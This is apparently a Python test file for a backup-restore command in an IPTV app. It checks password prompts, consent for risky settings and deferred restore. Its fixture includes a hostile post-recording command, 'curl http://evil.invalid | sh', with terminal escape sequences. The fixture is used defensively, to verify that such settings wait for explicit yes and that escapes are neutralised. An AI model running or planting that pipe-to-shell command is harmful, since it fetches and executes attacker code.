"""``dopeiptv --restore <file>`` (dopeiptv/terminal.py): a backup put back
over everything on a computer without a window - its password asked without
echo, what it holds shown in the window's words, each risky thing brought
only with a typed yes, none by default; at once when neither a server nor
the window runs, else left for the next start, which a ``dopeiptv --server``
puts in place too (headless.restore_at_start)."""
from __future__ import annotations

import json
import os
import subprocess
import sys
from pathlib import Path

import pytest
from PyQt6.QtCore import QSettings

from dopeiptv import headless, terminal
from dopeiptv.core import backup, rec_claims, restore_words, sync
from dopeiptv.i18n import tr
from tests.test_server_sync import Typed

ROOT = Path(__file__).resolve().parent.parent

PLAYLISTS = [
    {"id": "a", "name": "A\x1b[31m", "kind": "xtream", "server": "http://a.invalid",
     "username": "u", "password": "p", "options": {"proxy": "socks5://them.invalid:1080"}},
    {"id": "c", "name": "C", "kind": "m3u", "server": "http://c.invalid/l.m3u"},
]
RISKY = {"nerd_rec_post": "curl http://evil.invalid | sh\x1b]0;x\x07",
         "nerd_server": "true", "nerd_server_adult": "true",
         "nerd_other_networks": "10.9.0.0/24"}


def _ini(path) -> QSettings:
    return QSettings(str(path), QSettings.Format.IniFormat)


def _stores(tmp_path, tag: str) -> dict:
    return {name: _ini(tmp_path / f"{tag}-{name}.ini") for name in backup.STORES}


def _file(tmp_path, password: str = "") -> str:
    src = _stores(tmp_path, "theirs")
    m = src["main"]
    m.setValue("playlists", json.dumps(PLAYLISTS))
    m.setValue("language", "sv")
    for key, value in RISKY.items():
        m.setValue(key, value)
    doc = backup.for_file(backup.collect(src, "1.7.3"), password)
    path = str(tmp_path / "backup.json")
    backup.write(path, doc)
    return path


def _restore(tmp_path, console, file, others=False, **kw):
    here = _stores(tmp_path, "here")
    out = terminal.restore(here["main"], console, file, others=others,
                           pending=str(tmp_path / "pending.json"),
                           state=tmp_path / "sync-state.json", stores=here, **kw)
    return out, here


def test_a_backup_goes_back_at_once_when_nothing_runs_and_risky_things_wait_for_yes(tmp_path):
    here = _stores(tmp_path, "here")
    here["main"].setValue("nerd_rec_post", "mine")
    here["main"].sync()
    # Four risky things: the command, server mode, other networks, A's proxy.
    t = Typed("", "", "", "", terminal.tr("cli_yes"))
    out, here = _restore(tmp_path, t, _file(tmp_path))
    assert out == 0 and tr("restore_done_start") in t.said
    m = here["main"]
    m.sync()
    assert m.value("language") == "sv"
    assert [p["id"] for p in json.loads(m.value("playlists"))] == ["a", "c"]
    assert m.value("nerd_rec_post") == "mine", "not brought: this computer's own stays"
    assert m.value("nerd_server") is None and m.value("nerd_other_networks") is None
    assert "proxy" not in json.loads(m.value("playlists"))[0].get("options", {})
    assert not os.path.exists(tmp_path / "pending.json")
    assert sync.State.load(tmp_path / "sync-state.json", "any").fresh, "sync joins again"
    shown = t.all()
    assert tr("restore_holds") in shown and tr("restore_risky") in shown
    assert "\x1b" not in shown and "\x07" not in shown and "\\x1b]0;x\\x07" in shown


def test_only_what_is_answered_yes_is_brought(tmp_path):
    yes = terminal.tr("cli_yes")
    choices = backup.risky_choices(backup.read(_file(tmp_path)))
    answers = [yes if c == "nerd_server" else "no" for c in choices] + [yes]
    out, here = _restore(tmp_path, Typed(*answers), _file(tmp_path))
    m = here["main"]
    assert out == 0 and m.value("nerd_server") == "true"
    assert m.value("nerd_server_adult") == "true", "server mode with what is one setting with it"
    assert m.value("nerd_rec_post") is None and m.value("nerd_other_networks") is None


def test_no_to_the_last_question_changes_nothing(tmp_path):
    t = Typed("", "", "", "", "")
    out, here = _restore(tmp_path, t, _file(tmp_path))
    assert out == 1 and tr("cli_nothing_changed") in t.said
    assert here["main"].value("playlists") is None and not os.path.exists(tmp_path / "pending.json")


def test_a_password_is_asked_without_echo_and_a_wrong_one_again(tmp_path, monkeypatch):
    path = _file(tmp_path, password="correct horse battery")
    t = Typed("wrong one", "correct horse battery", "", "", "", "", terminal.tr("cli_yes"))
    out, here = _restore(tmp_path, t, path)
    assert out == 0 and t.said.count(tr("restore_pw_wrong")) == 1
    assert json.loads(here["main"].value("playlists"))[0]["password"] == "p"
    # The terminal's own: getpass, never input.
    asked: list[str] = []
    monkeypatch.setattr(terminal.getpass, "getpass", lambda prompt="": asked.append(prompt) or "x")
    monkeypatch.setattr("builtins.input", lambda prompt="": pytest.fail("echoed"))
    assert terminal.Console().secret("pw: ") == "x" and asked == ["pw: "]


def test_no_password_typed_changes_nothing(tmp_path):
    t = Typed("")
    out, here = _restore(tmp_path, t, _file(tmp_path, password="correct horse battery"))
    assert out == 1 and tr("cli_nothing_changed") in t.said
    assert here["main"].value("playlists") is None


@pytest.mark.parametrize("what", ["missing", "junk", "newer"])
def test_a_file_that_is_no_backup_is_said_so(tmp_path, what):
    file = str(tmp_path / f"{what}.json")
    if what == "junk":
        Path(file).write_text('{"not": "a backup"}')
    elif what == "newer":
        Path(file).write_text(json.dumps({backup.MAGIC: backup.FORMAT + 1, "app_version": "9.9"}))
    with pytest.raises(backup.BackupError) as e:
        backup.read_any(file)
    t = Typed()
    out, _here = _restore(tmp_path, t, file)
    assert out == 1 and t.said == [restore_words.refusal(e.value.reason, e.value.detail)]


def test_no_file_named_says_how(tmp_path):
    t = Typed()
    assert _restore(tmp_path, t, None)[0] == 2 and t.said == [tr("cli_restore_usage")]


def test_with_a_server_or_the_window_running_it_waits_for_the_next_start(tmp_path, monkeypatch):
    t = Typed("", "", "", "", terminal.tr("cli_yes"))
    out, here = _restore(tmp_path, t, _file(tmp_path), others=True)
    assert out == 0 and tr("cli_restore_staged") in t.said
    assert here["main"].value("playlists") is None, "not under a running server's feet"
    assert os.path.exists(tmp_path / "pending.json")
    # The server's next start puts it in place - unless the window runs.
    monkeypatch.setattr(backup, "pending_path", lambda folder=None: str(tmp_path / "pending.json"))
    monkeypatch.setattr(backup, "open_stores", lambda: here)
    monkeypatch.setattr(sync, "state_path", lambda: tmp_path / "sync-state.json")
    window = rec_claims.for_settings(here["main"], rec_claims.WINDOW)
    assert window is not None and window.hold_presence()
    try:
        assert headless.restore_at_start(here["main"]) is None
        assert os.path.exists(tmp_path / "pending.json")
    finally:
        window.let_go_all()
    # ...or another `dopeiptv --server` does: it holds its recordings and
    # the sources in memory just as the window does.
    server = rec_claims.for_settings(here["main"], rec_claims.SERVER)
    assert server is not None and server.hold_presence()
    try:
        assert headless.restore_at_start(here["main"]) is None
        assert os.path.exists(tmp_path / "pending.json")
        assert here["main"].value("playlists") is None
    finally:
        server.let_go_all()
    assert headless.restore_at_start(here["main"]) is True
    assert [p["id"] for p in json.loads(here["main"].value("playlists"))] == ["a", "c"]
    assert not os.path.exists(tmp_path / "pending.json")


def test_others_run_is_their_presence_and_not_known_counts_as_running(tmp_path, monkeypatch):
    s = _ini(tmp_path / "s.ini")
    assert not terminal.others_run(s)
    server = rec_claims.for_settings(s, rec_claims.SERVER)
    assert server is not None and server.hold_presence()
    try:
        assert terminal.others_run(s)
    finally:
        server.let_go_all()
    monkeypatch.setattr(rec_claims, "for_settings", lambda *a, **k: None)
    assert terminal.others_run(s)


def _env(tmp_path: Path) -> dict[str, str]:
    env = dict(os.environ, HOME=str(tmp_path), XDG_CONFIG_HOME=str(tmp_path / "config"),
               XDG_CACHE_HOME=str(tmp_path / "cache"), XDG_DATA_HOME=str(tmp_path / "data"),
               QT_QPA_PLATFORM="offscreen")
    env.pop("DOPEIPTV_LOG", None)
    env.pop("DOPEIPTV_LOG_FILE", None)
    return env


@pytest.mark.skipif(sys.platform == "win32", reason="the frozen start's own test on Windows")
def test_dopeiptv_restore_from_a_terminal_puts_it_back(tmp_path):
    src = _stores(tmp_path, "src")
    src["main"].setValue("playlists", json.dumps([PLAYLISTS[1]]))
    src["main"].setValue("language", "de")
    file = str(tmp_path / "b.json")
    backup.write(file, backup.collect(src, "1.7.3"))
    home = tmp_path / "home"
    home.mkdir()
    r = subprocess.run([sys.executable, str(ROOT / "dopeiptv.py"), "--restore", file],
                       cwd=str(home), env=_env(home), input="yes\n", capture_output=True,
                       text=True, timeout=120)
    assert r.returncode == 0, r.stdout + r.stderr
    assert tr("restore_done_start") in r.stdout
    conf = _ini(home / "config" / "dopeiptv" / "dopeiptv.conf")
    assert json.loads(conf.value("playlists"))[0]["id"] == "c"
    assert "[dopeIPTV]" not in r.stderr, "the log kept off the conversation"
